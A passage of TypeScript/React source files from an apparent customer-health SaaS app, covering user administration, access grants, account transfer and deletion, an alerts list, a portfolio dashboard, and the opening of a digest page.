          <div><label className="label" htmlFor="user-country">Location / Country</label><CountrySelect id="user-country" defaultValue={u.country} /></div>
          <div><label className="label">Reports to</label><select name="reports_to" defaultValue={u.reports_to ?? ""} className="input"><option value="">— (top of hierarchy)</option>{managerOptions.map((x) => <option key={x.id} value={x.id}>{x.name}</option>)}</select></div>
          <div className="flex items-end pb-2"><label className="flex items-center gap-2 text-sm"><input type="checkbox" name="is_company_admin" defaultChecked={!!u.is_company_admin} /> Company Admin</label></div>
          <div className="md:col-span-3"><Submit>Save</Submit></div>
        </ActionForm>
        {directs.length > 0 && <p className="muted mt-3">Direct reports: {directs.map((d) => d.name).join(", ")}</p>}
      </div>

      <div className="card">
        <h2 className="h2">Additional access (cross-scope)</h2>
        <p className="muted mb-3">On top of their own book and reporting subtree. Use for attrition coverage, peer backup or pod collaboration. Hold Ctrl/Cmd to select several.</p>
        <ActionForm action={setUserGrantsAction.bind(null, id)} className="grid gap-4 md:grid-cols-2">
          <div><label className="label">Extra Business Units / Teams</label>
            <select name="bu_ids" multiple defaultValue={[...buGrants].map(String)} className="input h-48">
              {bus.map((b) => <option key={b.id} value={b.id}>{b.label}</option>)}
            </select>
            <p className="mt-1 text-xs text-slate-500">Granting a parent unit also covers all of its sub-units.</p></div>
          <div><label className="label">Specific accounts</label>
            <select name="account_ids" multiple defaultValue={[...accGrants].map(String)} className="input h-48">
              {accounts.map((a) => <option key={a.id} value={a.id}>{a.name}</option>)}
            </select></div>
          <div className="md:col-span-2"><Submit>Save additional access</Submit></div>
        </ActionForm>
      </div>

      <div className="card">
        <h2 className="h2">Transfer accounts &amp; direct reports</h2>
        <p className="muted mb-3">
          Moves all {owned} owned account(s) and {directs.length} direct report(s) to another person in one step, for example on a promotion,
          a move to another team or project, leave or training. {u.name.split(" ")[0]} stays a user unless you tick Disable. Logged in the Company Audit Log.
        </p>
        <ActionForm action={offboardUserAction.bind(null, id)} className="flex flex-wrap items-end gap-3">
          <div className="w-72"><label className="label" htmlFor="successor">Transfer to</label>
            <select id="successor" name="to_user_id" required className="input"><option value="">Select…</option>
              {manager && manager.status === "active" && <option value={manager.id}>{manager.name} (reporting manager)</option>}
              {users.filter((x) => x.status === "active" && x.id !== id && x.id !== manager?.id).map((x) => <option key={x.id} value={x.id}>{x.name}</option>)}
            </select></div>
          <label className="flex items-center gap-2 pb-2 text-sm"><input type="checkbox" name="move_grants" defaultChecked /> Also move additional access</label>
          <label className="flex items-center gap-2 pb-2 text-sm"><input type="checkbox" name="disable" /> Disable {u.name.split(" ")[0]} afterwards</label>
          <Submit className="btn-secondary">Transfer</Submit>
        </ActionForm>
      </div>

      <div className="card border-rose-200">
        <h2 className="h2 text-rose-700">Delete user</h2>
        {owned || directs.length ? (
          <p className="text-sm text-slate-600">
            {u.name.split(" ")[0]} still has {owned} account(s) and {directs.length} direct report(s). Transfer them above first; then you can delete.
            {manager ? ` If no one else can take them yet, transfer them to the reporting manager, ${manager.name}.` : ""}
          </p>
        ) : (
          <>
            <p className="muted mb-3">
              Removes {u.name} and their sign-in email from the system. A backup is taken first. The audit log keeps their name as
              &quot;deleted user&quot;. This cannot be undone from the app.
            </p>
            <ActionForm action={deleteUserAction.bind(null, id)} className="grid gap-3 md:grid-cols-3">
              <div><label className="label" htmlFor="del-reason">Reason</label>
                <select id="del-reason" name="reason" required className="input" defaultValue="">
                  <option value="" disabled>Select…</option>
                  {USER_DELETE_REASONS.map((r) => <option key={r} value={r}>{r}</option>)}
                </select></div>
              <div><label className="label" htmlFor="del-other">Details (required for Other)</label>
                <input id="del-other" name="reason_other" maxLength={300} className="input" /></div>
              <div><label className="label" htmlFor="del-confirm">Type {u.email} to confirm</label>
                <input id="del-confirm" name="confirm" required autoComplete="off" className="input" /></div>
              <div className="md:col-span-3"><Submit className="btn-danger" pendingText="Backing up and deleting…">Delete user</Submit></div>
            </ActionForm>
          </>
        )}
      </div>
    </div>
  );
}
```

### app/w/admin/users/page.tsx

84 lines

```tsx
import Link from "next/link";
import { requireTenantAdmin } from "@/lib/auth";
import { db } from "@/lib/db";
import { lookups } from "@/lib/queries";
import { PageHeader, Pill } from "@/components/ui";
import { ActionForm, PasswordInput, Submit } from "@/components/forms";
import { createUserAction } from "@/app/actions/org";
import type { User } from "@/lib/types";
import { CountrySelect } from "@/components/country-select";
import { countryCode } from "@/lib/countries";
import { lockedUntil, lockTime } from "@/lib/login-guard";

type Row = User & { role: string | null; bu: string | null; accounts: number; reports: number; grants: number };

export default async function UsersPage({ searchParams }: { searchParams: Promise<{ deleted?: string }> }) {
  const { deleted } = await searchParams;
  const ctx = await requireTenantAdmin();
  const t = ctx.tenant.id;
  const users = db().prepare(
    `SELECT u.*, r.name role, b.name bu,
      (SELECT COUNT(*) FROM accounts a WHERE a.owner_id = u.id) accounts,
      (SELECT COUNT(*) FROM users x WHERE x.reports_to = u.id) reports,
      (SELECT COUNT(*) FROM user_bu_grants g WHERE g.user_id = u.id) + (SELECT COUNT(*) FROM user_account_grants g WHERE g.user_id = u.id) grants
     FROM users u LEFT JOIN roles r ON r.id = u.role_id LEFT JOIN business_units b ON b.id = u.bu_id
     WHERE u.tenant_id = ? ORDER BY u.name`
  ).all(t) as Row[];
  const { roles, bus } = lookups(t);
  const active = users.filter((u) => u.status === "active");

  // build org tree (unlimited depth)
  const children = new Map<number | null, Row[]>();
  const ids = new Set(users.map((u) => u.id));
  users.forEach((u) => {
    const k = u.reports_to && ids.has(u.reports_to) ? u.reports_to : null;
    children.set(k, [...(children.get(k) ?? []), u]);
  });
  const Tree = ({ parent, depth }: { parent: number | null; depth: number }): React.ReactNode =>
    (children.get(parent) ?? []).map((u) => (
      <div key={u.id}>
        <div className="flex items-center gap-2 border-b border-slate-100 py-1.5 text-sm" style={{ paddingLeft: depth * 22 }}>
          <span className="text-slate-300">{depth > 0 ? "└" : "•"}</span>
          <Link href={`/w/admin/users/${u.id}`} className={`link font-medium ${u.status !== "active" ? "line-through opacity-60" : ""}`}>{u.name}</Link>
          <span className="text-xs text-slate-500">{u.designation ?? u.role ?? "No role"}{u.bu ? ` · ${u.bu}` : ""}</span>
          {u.country && <span title={u.country}><Pill>{countryCode(u.country) ?? u.country}</Pill></span>}
          {u.is_company_admin ? <Pill tone="indigo">Admin</Pill> : null}
          {u.status !== "active" && <Pill tone="rose">Disabled</Pill>}
          {lockedUntil(u.email) && <Link href={`/w/admin/users/${u.id}`}><Pill tone="amber">Locked until {lockTime(lockedUntil(u.email)!)}</Pill></Link>}
          <span className="ml-auto text-xs text-slate-400">{u.accounts} accts · {u.reports} reports{u.grants ? ` · ${u.grants} extra access` : ""}</span>
        </div>
        <Tree parent={u.id} depth={depth + 1} />
      </div>
    ));

  return (
    <div className="max-w-6xl space-y-6">
      <PageHeader title="Users & Access" subtitle={`${active.length} of ${ctx.tenant.seat_limit} seats used (${ctx.tenant.plan_tier} plan)`} />
      {deleted && (
        <div role="status" className="mb-6 rounded-md border border-emerald-200 bg-emerald-50 px-4 py-3 text-sm text-emerald-900">
          <strong>{deleted}</strong> was deleted. A backup taken just before is in the archives folder.
        </div>
      )}
      <div className="card">
        <h2 className="h2 mb-3">Add user</h2>
        {roles.length === 0 && <p className="mb-3 text-sm text-amber-700">Tip: create Roles and Business Units first under <Link className="link" href="/w/admin/org">Roles &amp; Business Units</Link>.</p>}
        <ActionForm action={createUserAction} resetOnSuccess className="grid gap-3 md:grid-cols-4">
          <div><label className="label">Name</label><input name="name" required className="input" /></div>
          <div><label className="label">Email</label><input name="email" type="email" required className="input" /></div>
          <div><label className="label">Role</label><select name="role_id" className="input"><option value="">—</option>{roles.map((r) => <option key={r.id} value={r.id}>{r.name}</option>)}</select></div>
          <div><label className="label">Business Unit</label><select name="bu_id" className="input"><option value="">—</option>{bus.map((b) => <option key={b.id} value={b.id}>{b.label}</option>)}</select></div>
          <div><label className="label">Designation</label><input name="designation" maxLength={100} placeholder="e.g. Senior CSM" className="input" /></div>
          <div><label className="label" htmlFor="new-user-country">Location / Country</label><CountrySelect id="new-user-country" /></div>
          <div><label className="label">Reports to</label><select name="reports_to" className="input"><option value="">— (top of hierarchy)</option>{active.map((u) => <option key={u.id} value={u.id}>{u.name}{u.role ? ` (${u.role})` : ""}</option>)}</select></div>
          <PasswordInput name="password" label="Password (blank = generate)" type="text" optional autoComplete="off" />
          <div className="flex items-end gap-2 pb-2"><label className="flex items-center gap-2 text-sm"><input type="checkbox" name="is_company_admin" /> Company Admin</label></div>
          <div className="flex items-end"><Submit>Add user</Submit></div>
        </ActionForm>
      </div>
      <div className="card">
        <h2 className="h2 mb-3">Reporting hierarchy</h2>
        {users.length === 0 ? <p className="muted">No users.</p> : <Tree parent={null} depth={0} />}
      </div>
    </div>
  );
}
```

### app/w/alerts/page.tsx

57 lines

```tsx
import { requireTenant } from "@/lib/auth";
import { lookups } from "@/lib/queries";
import { activeAlertCounts, scopedAlerts } from "@/lib/alerts";
import { CATEGORY_LABEL, METRIC_CATEGORIES } from "@/lib/categories";
import { FilterBar } from "@/components/filter-bar";
import { PageHeader, Empty } from "@/components/ui";
import { AlertsTable } from "@/components/alerts-table";

type SP = { status?: string; severity?: string; owner?: string; bu?: string; category?: string; kind?: string };

export default async function AlertsPage({ searchParams }: { searchParams: Promise<SP> }) {
  const ctx = await requireTenant();
  const sp = await searchParams;
  const { users, bus } = lookups(ctx.tenant.id);
  const rows = scopedAlerts(ctx, sp);
  const counts = activeAlertCounts(ctx);
  const active = Object.values(sp).some((v) => v);
  return (
    <div className="max-w-7xl space-y-5">
      <PageHeader
        title="Alerts"
        subtitle={`Early warnings raised by health rules and score drops on the accounts in your view. ${counts.total} need action (${counts.red} Red · ${counts.yellow} Amber · ${counts.info} Info). Resolving or suppressing needs a reason; an alert closes by itself when its rule stops firing.`}
      />
      <FilterBar active={active} clearHref="/w/alerts">
        <select name="status" defaultValue={sp.status ?? ""} className="input w-48" aria-label="Status">
          <option value="">Open + Acknowledged</option><option value="open">Open</option><option value="acknowledged">Acknowledged</option>
          <option value="suppressed">Suppressed</option><option value="resolved">Resolved</option><option value="all">All statuses</option>
        </select>
        <select name="severity" defaultValue={sp.severity ?? ""} className="input w-36" aria-label="Severity">
          <option value="">All severities</option><option value="red">Red</option><option value="amber">Amber</option><option value="info">Info</option>
        </select>
        <select name="owner" defaultValue={sp.owner ?? ""} className="input w-44" aria-label="Owner">
          <option value="">All owners</option><option value="none">Unassigned</option>
          {users.map((u) => <option key={u.id} value={u.id}>{u.name}</option>)}
        </select>
        <select name="bu" defaultValue={sp.bu ?? ""} className="input w-52" aria-label="Business unit">
          <option value="">All business units</option><option value="none">No unit</option>
          {bus.map((b) => <option key={b.id} value={b.id}>{b.label}</option>)}
        </select>
        <select name="category" defaultValue={sp.category ?? ""} className="input w-40" aria-label="Category">
          <option value="">All categories</option>
          {METRIC_CATEGORIES.map((c) => <option key={c} value={c}>{CATEGORY_LABEL[c]}</option>)}
          <option value="none">None (score drops)</option>
        </select>
        <select name="kind" defaultValue={sp.kind ?? ""} className="input w-36" aria-label="Type">
          <option value="">All types</option><option value="rule">Rule alerts</option><option value="score_drop">Score drops</option>
        </select>
      </FilterBar>
      {rows.length === 0 ? <Empty>{active ? "No alerts match these filters." : "No open alerts in your view. 🎉"}</Empty> : (
        <div className="card p-0">
          <AlertsTable rows={rows} />
          {rows.length >= 500 && <p className="muted px-5 pb-4">Showing the first 500. Narrow the filters to see more.</p>}
        </div>
      )}
    </div>
  );
}
```

### app/w/dashboard/page.tsx

293 lines

```tsx
import Link from "next/link";
import { FilterBar } from "@/components/filter-bar";
import { requireTenant } from "@/lib/auth";
import { db } from "@/lib/db";
import { lookups, scopedAccounts, valuesByAccount } from "@/lib/queries";
import { tenantMetrics } from "@/lib/accounts";
import { buTree } from "@/lib/bu";
import { statusParam } from "@/lib/status";
import type { Explain } from "@/lib/types";
import { ruleCategories } from "@/lib/scoring";
import { activeAlertCounts } from "@/lib/alerts";
import { CATEGORY_LABEL, METRIC_CATEGORIES, type MetricCategory } from "@/lib/categories";
import { PageHeader, Empty, StatusBadge } from "@/components/ui";
import { familyStats } from "@/lib/hierarchy";
import { PrintButton } from "@/components/print-button";
import { APP_TIME_ZONE, daysBetween, todayIn } from "@/lib/dates";
import {
  Bars, Donut, Legend, ScoreLine, ShareBar, StackedColumns, StackedRows, TableView,
  STATUS_COLOR, STATUS_KEYS, STATUS_NAME, emptyCounts, type StatusCounts, type StatusKey,
} from "@/components/charts";

const ARR_RE = /\bARR\b|annual recurring revenue/i;
const money = (n: number) =>
  n >= 1e9 ? `$${(n / 1e9).toFixed(1)}B` : n >= 1e6 ? `$${(n / 1e6).toFixed(1)}M` : n >= 1e3 ? `$${Math.round(n / 1e3)}K` : `$${Math.round(n)}`;
const sqlTs = (d: Date) => d.toISOString().replace("T", " ").slice(0, 19);

function Panel({ title, subtitle, children, className = "" }: { title: string; subtitle?: string; children: React.ReactNode; className?: string }) {
  return (
    <section className={`card print-break-avoid ${className}`}>
      <h2 className="h2">{title}</h2>
      {subtitle && <p className="mb-4 mt-0.5 text-xs text-slate-500">{subtitle}</p>}
      {children}
    </section>
  );
}

export default async function DashboardPage({ searchParams }: { searchParams: Promise<{ bu?: string }> }) {
  const ctx = await requireTenant();
  const t = ctx.tenant;
  const sp = await searchParams;
  const { bus } = lookups(t.id);
  const buSel = sp.bu && (sp.bu === "none" || bus.some((b) => String(b.id) === sp.bu)) ? sp.bu : "";
  const rows = scopedAccounts(ctx, buSel ? { bu: buSel } : {}); // same visibility rules as Accounts
  const key = (s: string | null): StatusKey => (s as StatusKey) ?? "none";
  const now = new Date();
  const today = todayIn(); // calendar date in India, not UTC
  const generated = now.toLocaleString("en-GB", { day: "2-digit", month: "short", year: "numeric", hour: "2-digit", minute: "2-digit", timeZoneName: "short", timeZone: APP_TIME_ZONE });
  const buName = buSel === "none" ? "No unit" : bus.find((b) => String(b.id) === buSel)?.name;

  // 1 · Portfolio health distribution (+ ARR share when the tenant tracks ARR)
  const counts = emptyCounts();
  rows.forEach((r) => counts[key(r.status)]++);
  const arrMetric = tenantMetrics(t.id).find((m) => m.format === "currency" && ARR_RE.test(m.name));
  const vals = arrMetric ? valuesByAccount(t.id, rows.map((r) => r.id)) : null;
  const arrOf = (id: number) => (arrMetric ? vals!.get(id)?.get(arrMetric.id)?.value_num ?? 0 : 0);
  const arr = emptyCounts();
  rows.forEach((r) => (arr[key(r.status)] += arrOf(r.id)));
  const arrTotal = STATUS_KEYS.reduce((s, k) => s + arr[k], 0);
  const scored = rows.filter((r) => r.score != null);
  const avg = scored.length ? Math.round(scored.reduce((s, r) => s + r.score!, 0) / scored.length) : null;

  // 2 · Health by business unit (parents roll up their sub-units)
  const tree = buTree(t.id);
  const direct = new Map<number | null, StatusCounts>();
  rows.forEach((r) => { const c = direct.get(r.bu_id) ?? emptyCounts(); c[key(r.status)]++; direct.set(r.bu_id, c); });
  const buRows = tree.map((b) => {
    const c = emptyCounts();
    for (const d of tree) if (d.id === b.id || d.path.includes(b.id)) { const e = direct.get(d.id); if (e) STATUS_KEYS.forEach((k) => (c[k] += e[k])); }
    return { key: String(b.id), label: b.name, depth: b.depth, counts: c };
  }).filter((r) => STATUS_KEYS.some((k) => r.counts[k] > 0));
  if (direct.get(null)) buRows.push({ key: "none", label: "Unassigned", depth: 0, counts: direct.get(null)! });

  // 3 · Renewal pipeline & risk horizon
  const buckets = [
    { label: "≤ 30d", min: 0, max: 30 }, { label: "31–60d", min: 31, max: 60 },
    { label: "61–90d", min: 61, max: 90 }, { label: "> 90d", min: 91, max: Infinity },
  ].map((b) => ({ ...b, counts: emptyCounts(), arr: 0 }));
  let overdue = 0, noDate = 0;
  for (const r of rows) {
    if (!r.renewal_date) { noDate++; continue; }
    const days = daysBetween(today, r.renewal_date);
    if (days < 0) { overdue++; continue; }
    const b = buckets.find((x) => days >= x.min && days <= x.max)!;
    b.counts[key(r.status)]++; b.arr += arrOf(r.id);
  }
  const atRisk90 = buckets.slice(0, 3).reduce((s, b) => s + b.counts.red + b.counts.yellow, 0);
  const atRiskArr90 = arrMetric ? rows.filter((r) => {
    if (!r.renewal_date || (r.status !== "red" && r.status !== "yellow")) return false;
    const d = daysBetween(today, r.renewal_date);
    return d >= 0 && d <= 90;
  }).reduce((s, r) => s + arrOf(r.id), 0) : 0;

  // 4 · Top fired early-warning drivers + regional / country breakdown
  const fired = new Map<string, { n: number; points: number }>();
  // health drivers by category: points lost across the accounts in view, and how many accounts lose points there
  const catNow = ruleCategories(t.id);
  const catLoss = new Map<MetricCategory, { lost: number; accounts: number }>();
  for (const r of rows) {
    if (!r.explain_json) continue;
    const ex = JSON.parse(r.explain_json) as Explain;
    const hit = new Set<MetricCategory>();
    for (const f of ex.fired) {
      if (f.points >= 0) continue;
      const c = f.category ?? catNow.get(f.ruleId) ?? "other";
      const e = catLoss.get(c) ?? { lost: 0, accounts: 0 };
      e.lost += -f.points;
      if (!hit.has(c)) { e.accounts++; hit.add(c); }
      catLoss.set(c, e);
    }
    for (const f of ex.fired) {
      if (f.points >= 0 && f.flag === "none") continue; // early warnings only: deductions or flags
      const e = fired.get(f.name) ?? { n: 0, points: f.points };
      e.n++; fired.set(f.name, e);
    }
  }
  const drivers = [...fired.entries()].sort((a, b) => b[1].n - a[1].n).slice(0, 8)
    .map(([label, e]) => ({ label, value: e.n, sub: `${e.points > 0 ? "+" : ""}${e.points} pts` }));
  const categoryRows = METRIC_CATEGORIES.filter((c) => catLoss.has(c)).map((c) => ({ c, ...catLoss.get(c)! })).sort((x, y) => y.lost - x.lost);
  const countryOf = new Map(tree.map((b) => [b.id, b.effective_country]));
  const byCountry = new Map<string, StatusCounts>();
  rows.forEach((r) => {
    const c = (r.bu_id != null ? countryOf.get(r.bu_id) : null) ?? "Unspecified";
    const e = byCountry.get(c) ?? emptyCounts(); e[key(r.status)]++; byCountry.set(c, e);
  });
  const countryRows = [...byCountry.entries()]
    .sort((a, b) => (a[0] === "Unspecified" ? 1 : b[0] === "Unspecified" ? -1 : STATUS_KEYS.reduce((s, k) => s + b[1][k], 0) - STATUS_KEYS.reduce((s, k) => s + a[1][k], 0)))
    .map(([c, counts]) => ({ key: c, label: c, counts }));

  // Trend: average score of accounts in view at the end of each of the last 12 weeks (score_history)
  const ids = rows.map((r) => r.id);
  const weeks = Array.from({ length: 12 }, (_, i) => new Date(now.getTime() - (11 - i) * 7 * 864e5));
  const hist = new Map<number, { at: string; score: number }[]>();
  for (let i = 0; i < ids.length; i += 500) {
    const chunk = ids.slice(i, i + 500);
    (db().prepare(`SELECT account_id, score, recorded_at at FROM score_history WHERE tenant_id = ? AND account_id IN (${chunk.map(() => "?").join(",")}) ORDER BY recorded_at, id`)
      .all(t.id, ...chunk) as { account_id: number; score: number; at: string }[])
      .forEach((h) => hist.set(h.account_id, [...(hist.get(h.account_id) ?? []), h]));
  }
  const trend = weeks.map((w) => {
    const cut = sqlTs(w);
    const s: number[] = [];
    hist.forEach((list) => { let last: number | null = null; for (const h of list) { if (h.at <= cut) last = h.score; else break; } if (last != null) s.push(last); });
    return { label: w.toLocaleDateString("en-GB", { day: "2-digit", month: "short" }), value: s.length ? Math.round(s.reduce((a, b) => a + b, 0) / s.length) : null };
  });
  const firstTrend = trend.find((p) => p.value != null)?.value ?? null;
  const lastTrend = trend[trend.length - 1].value;

  // 5 · Top customer Parent account families (Parent + its Children in view; each account still counted once above)
  const kidsOf = new Map<number, typeof rows>();
  rows.forEach((r) => { if (r.parent_account_id != null) kidsOf.set(r.parent_account_id, [...(kidsOf.get(r.parent_account_id) ?? []), r]); });
  const topFamilies = rows.filter((p) => p.parent_account_id == null && kidsOf.has(p.id))
    .map((p) => ({ p, s: familyStats(t, p, kidsOf.get(p.id)!, arrOf) }))
    .sort((x, y) => y.s.arrTotal - x.s.arrTotal || y.s.members - x.s.members || x.p.name.localeCompare(y.p.name))
    .slice(0, 6);

  const alertCounts = activeAlertCounts(ctx, new Set(rows.map((r) => r.id)));
  const fileName = `Retentia-Dashboard-${t.name.replace(/[^A-Za-z0-9]+/g, "-")}-${today}`;
  const kpi = (label: string, value: string | number, sub?: string, tone = "text-slate-900") => (
    <div className="card py-4"><div className="label">{label}</div><div className={`text-2xl font-semibold tabular-nums ${tone}`}>{value}</div>{sub && <div className="mt-0.5 text-xs text-slate-500">{sub}</div>}</div>
  );

  return (
    <div className="max-w-6xl space-y-6">
      <div className="print-only mb-2 border-b border-slate-300 pb-3">
        <div className="flex items-end justify-between">
          <div><div className="text-xl font-semibold text-slate-900">Customer Health Dashboard · {t.name}</div>
            <div className="text-xs text-slate-600">{buName ? `Internal business unit: ${buName} (incl. sub-units)` : ctx.isAdmin ? "All accounts in the company" : `Accounts visible to ${ctx.user.name}`} · {rows.length} account(s)</div></div>
          <div className="text-right text-xs text-slate-600">Generated {generated}<br />Prepared by {ctx.user.name}</div>
        </div>
      </div>

      <div className="no-print">
        <PageHeader
          title="Dashboard"
          subtitle={`Live portfolio view · ${rows.length} account(s) in your view${buName ? ` · ${buName} incl. sub-units` : ""} · updated ${generated}`}
          actions={<PrintButton fileName={fileName} />}
        />
        <FilterBar className="-mt-2 flex flex-wrap items-center gap-2" active={!!buSel} clearHref="/w/dashboard">
          <label htmlFor="dash-bu" className="text-xs font-medium text-slate-500">Internal business unit</label>
          <select id="dash-bu" name="bu" defaultValue={buSel} className="input w-64">
            <option value="">All internal units in my view</option><option value="none">No unit</option>
            {bus.map((b) => <option key={b.id} value={b.id}>{b.label}</option>)}
          </select>
        </FilterBar>
      </div>

      {rows.length === 0 ? <Empty>No accounts in this view yet.</Empty> : (
        <>
          <div className="grid grid-cols-2 gap-4 md:grid-cols-5">
            {kpi("Accounts", rows.length, `${counts.none} not scored`)}
            {kpi("Avg health score", avg ?? "—", firstTrend != null && lastTrend != null ? `${lastTrend - firstTrend >= 0 ? "▲" : "▼"} ${Math.abs(lastTrend - firstTrend)} over 12 weeks` : undefined)}
            {kpi("At-risk renewals ≤ 90d", atRisk90, "Red or Amber, renewing in 90 days", atRisk90 ? "text-rose-600" : undefined)}
            {arrMetric ? kpi(`${arrMetric.name} at risk ≤ 90d`, money(atRiskArr90), `of ${money(arrTotal)} total ${arrMetric.name}`, atRiskArr90 ? "text-rose-600" : undefined)
              : kpi("Overdue renewals", overdue, "renewal date has passed", overdue ? "text-amber-600" : undefined)}
            <Link href={`/w/alerts${buSel ? `?bu=${buSel}` : ""}`} className="card block py-4 hover:ring-1 hover:ring-indigo-300" aria-label="Open alerts">
              <div className="label">Open alerts</div>
              <div className={`text-2xl font-semibold tabular-nums ${alertCounts.red ? "text-rose-600" : alertCounts.total ? "text-amber-600" : "text-slate-900"}`}>{alertCounts.total}</div>
              <div className="mt-0.5 text-xs"><span className="text-rose-600">{alertCounts.red} Red</span> · <span className="text-amber-600">{alertCounts.yellow} Amber</span>{alertCounts.info ? <> · <span className="text-slate-500">{alertCounts.info} Info</span></> : null}</div>
            </Link>
          </div>

          <div className="grid gap-6 lg:grid-cols-5">
            <Panel title="Portfolio health distribution" subtitle="Accounts by current health status" className="lg:col-span-2">
              <div className="flex flex-wrap items-center gap-6">
                <Donut counts={counts} size={170} />
                <ul className="space-y-1.5 text-sm">
                  {STATUS_KEYS.map((k) => (
                    <li key={k}>
                      {k === "none" ? <span className="flex items-center gap-2"><Sw k={k} /> {STATUS_NAME[k]} <b className="tabular-nums">{counts[k]}</b></span>
                        : <Link className="flex items-center gap-2 hover:text-indigo-600" href={`/w/accounts?status=${statusParam(k)}${buSel ? `&bu=${buSel}` : ""}`}><Sw k={k} /> {STATUS_NAME[k]} <b className="tabular-nums">{counts[k]}</b>
                          <span className="text-xs text-slate-400">{Math.round((counts[k] / rows.length) * 100)}%</span></Link>}
                    </li>
                  ))}
                </ul>
              </div>
              {arrMetric && arrTotal > 0 && (
                <div className="mt-5">
                  <div className="label">{arrMetric.name} share by health</div>
                  <ShareBar values={arr} format={money} />
                </div>
              )}
              <TableView head={["Status", "Accounts", ...(arrMetric ? [arrMetric.name] : [])]} rows={STATUS_KEYS.map((k) => [STATUS_NAME[k], counts[k], ...(arrMetric ? [money(arr[k])] : [])])} />
            </Panel>

            <Panel title="Health & risk by internal business unit" subtitle="Your own teams / regions (not customer hierarchy). Parent units include their sub-units; click a unit to open its accounts" className="lg:col-span-3">
              <div className="mb-3"><Legend /></div>
              {buRows.length ? <StackedRows rows={buRows} href={(k) => `/w/accounts?bu=${k}`} /> : <p className="muted">No business units in use.</p>}
              <TableView head={["Unit", ...STATUS_KEYS.map((k) => STATUS_NAME[k]), "Total"]} rows={buRows.map((r) => [`${"· ".repeat(r.depth)}${r.label}`, ...STATUS_KEYS.map((k) => r.counts[k]), STATUS_KEYS.reduce((s, k) => s + r.counts[k], 0)])} />
            </Panel>
          </div>

          <div className="grid gap-6 lg:grid-cols-2">
            <Panel title="Renewal pipeline & risk horizon" subtitle={`Upcoming renewals by days from today, split by health${overdue || noDate ? ` · ${overdue} overdue, ${noDate} without a date (not shown)` : ""}`}>
              <div className="mb-2"><Legend /></div>
              <StackedColumns cols={buckets.map((b) => ({ label: b.label, counts: b.counts, note: arrMetric && b.arr ? money(b.arr) : undefined }))} />
              <TableView head={["Window", ...STATUS_KEYS.map((k) => STATUS_NAME[k]), ...(arrMetric ? [arrMetric.name] : [])]} rows={buckets.map((b) => [b.label, ...STATUS_KEYS.map((k) => b.counts[k]), ...(arrMetric ? [money(b.arr)] : [])])} />
            </Panel>

            <Panel title="Average health score trend" subtitle="Accounts in view, end of each week (last 12 weeks); dashed lines mark the Green and Amber thresholds">
              {trend.some((p) => p.value != null) ? <ScoreLine points={trend} bands={{ green: t.green_min, amber: t.yellow_min }} /> : <p className="muted">No score history yet.</p>}
              <TableView head={["Week ending", "Avg score"]} rows={trend.map((p) => [p.label, p.value ?? "—"])} />
            </Panel>
          </div>

          <div className="grid gap-6 lg:grid-cols-2">
            <Panel title="Health drivers by category" subtitle="Total health points lost in each metric category across the accounts in view, and how many accounts lose points there">
              {categoryRows.length ? <Bars rows={categoryRows.map((r) => ({ label: CATEGORY_LABEL[r.c], value: r.lost, note: `${r.accounts} account${r.accounts === 1 ? "" : "s"}` }))} unit=" pts" />
                : <p className="muted">No rules are deducting points. 🎉</p>}
              <TableView head={["Category", "Points lost", "Accounts affected"]} rows={categoryRows.map((r) => [CATEGORY_LABEL[r.c], r.lost, r.accounts])} />
            </Panel>

            <Panel title="Top fired early-warning drivers" subtitle="Rules that deduct points or flag Amber/Red, by number of accounts they fire on">
              {drivers.length ? <Bars rows={drivers} /> : <p className="muted">No early-warning rules are firing. 🎉</p>}
              <TableView head={["Rule", "Accounts", "Points"]} rows={drivers.map((d) => [d.label, d.value, d.sub ?? ""])} />
            </Panel>
          </div>

          <Panel title="Regional / country breakdown" subtitle="Accounts by the country of their internal business unit (inherited from parent units)">
            <div className="mb-3"><Legend /></div>
            <StackedRows rows={countryRows} />
            <TableView head={["Country", ...STATUS_KEYS.map((k) => STATUS_NAME[k])]} rows={countryRows.map((r) => [r.label, ...STATUS_KEYS.map((k) => r.counts[k])])} />
          </Panel>
          {topFamilies.length > 0 && (
            <Panel title="Top parent account families" subtitle={`Customer Parent accounts with their Child accounts in your view${arrMetric ? `, by combined family ${arrMetric.name}` : ""}. Portfolio figures above count each account once.`}>
              <div className="overflow-x-auto">
                <table className="table">
                  <thead><tr><th>Parent family</th><th className="text-right">Accounts</th>{arrMetric && <th className="text-right">Family {arrMetric.name}</th>}<th>Health mix</th><th>Family health</th><th>Earliest renewal</th></tr></thead>
                  <tbody>
                    {topFamilies.map(({ p, s }) => (
                      <tr key={p.id}>
                        <td className="font-medium"><Link className="link" href={`/w/accounts/${p.id}#family`}>{p.name}</Link>{p.child_dimension_type && <div className="text-xs font-normal text-slate-400">by {p.child_dimension_type}</div>}</td>
                        <td className="text-right tabular-nums">1 + {s.members - 1}</td>
                        {arrMetric && <td className="text-right tabular-nums">{money(s.arrTotal)}</td>}
                        <td className="whitespace-nowrap text-xs tabular-nums"><span className="text-emerald-600">{s.counts.green} G</span> · <span className="text-amber-600">{s.counts.yellow} A</span> · <span className="text-rose-600">{s.counts.red} R</span></td>
                        <td><StatusBadge status={s.overall} score={s.avgScore} /></td>
                        <td className="whitespace-nowrap text-xs">{s.earliest ? <>{s.earliest.days} d · {s.earliest.name}</> : "—"}</td>
                      </tr>
                    ))}
                  </tbody>
                </table>
              </div>
            </Panel>
          )}
          <p className="text-xs text-slate-400">Figures come straight from the live database each time this page loads, using the same visibility as your Accounts list.</p>
        </>
      )}
    </div>
  );
}

function Sw({ k }: { k: StatusKey }) {
  return <span className="inline-block h-2.5 w-2.5 rounded-sm" style={{ background: STATUS_COLOR[k] }} aria-hidden="true" />;
}
```

### app/w/digest/page.tsx

97 lines

```tsx
import Link from "next/link";
import { requireTenant } from "@/lib/auth";
import { buildDigest } from "@/lib/digest";
import { PageHeader, StatusBadge, Empty, fmtDate } from "@/components/ui";
import { AlertsTable } from "@/components/alerts-table";

export default async function DigestPage() {
  const ctx = await requireTenant();
  const d = buildDigest(ctx);
  const label = { daily: "Daily", weekly: "Weekly", monthly: "Monthly" }[d.schedule];
  return (
    <div className="max-w-6xl space-y-6">
      <PageHeader
        title="Digest & Action Report"
        subtitle={`${label} report · changes since ${fmtDate(d.since.toISOString())} · ${d.accounts} account(s) in your visibility${ctx.isAdmin ? " (whole company)" : ""}`}
        actions={<><a className="btn-secondary" href="/api/digest/export?format=xlsx">Export .xlsx</a><a className="btn-secondary" href="/api/digest/export?format=csv">Export .csv</a></>}
      />
      <div className="grid grid-cols-2 gap-4 md:grid-cols-4">
